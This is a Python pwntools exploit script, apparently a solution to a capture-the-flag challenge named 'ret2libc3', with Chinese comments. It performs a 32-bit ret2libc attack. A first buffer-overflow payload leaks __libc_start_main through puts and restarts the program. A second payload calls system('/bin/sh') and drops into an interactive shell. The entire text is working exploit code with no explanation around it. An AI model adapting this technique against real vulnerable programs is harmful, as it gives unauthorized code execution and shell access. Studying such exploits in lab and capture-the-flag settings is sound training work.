#!/usr/bin/env python3
from pwn import *
import time

context.binary = "./ret2libc3"
context.log_level = "info"

elf = ELF("./ret2libc3")

offset       = 108
puts_plt     = elf.plt["puts"]
start        = elf.symbols["_start"]
libc_start_main_got = elf.got["__libc_start_main"]

io = process("./ret2libc3")

# 从 /proc/<pid>/maps 解析本进程实际加载的 libc，避免不同发行版/多架构路径差异
libc_path = None
for _ in range(100):
    try:
        with open("/proc/%d/maps" % io.pid) as f:
            for line in f:
                if "libc.so.6" in line:
                    libc_path = line.split()[-1]
                    break
    except FileNotFoundError:
        pass
    if libc_path:
        break
    time.sleep(0.01)
if not libc_path:
    log.failure("cannot locate libc for pid %d" % io.pid)
    raise SystemExit(1)
libc = ELF(libc_path)
log.info("loaded libc: %s" % libc_path)
log.info("system offset: %#x" % libc.symbols["system"])

io.recvuntil(b"Can you find it !?")

# 第一段: puts(__libc_start_main@got) 泄漏 libc 地址, 返回 _start 重启程序
payload1  = b"A" * offset + p32(puts_plt) + p32(start) + p32(libc_start_main_got)
io.sendline(payload1)

libc_start_main = u32(io.recv(4))
libc_base = libc_start_main - libc.symbols["__libc_start_main"]
system    = libc_base + libc.symbols["system"]
binsh     = libc_base + next(libc.search(b"/bin/sh\x00"))

log.success("libc_base  -> %#x" % libc_base)
log.success("system     -> %#x" % system)
log.success("/bin/sh    -> %#x" % binsh)

io.recvuntil(b"Can you find it !?")

# 第二段: system("/bin/sh")
payload2  = b"A" * offset + p32(system) + p32(0xdeadbeef) + p32(binsh)
io.sendline(payload2)
io.interactive()
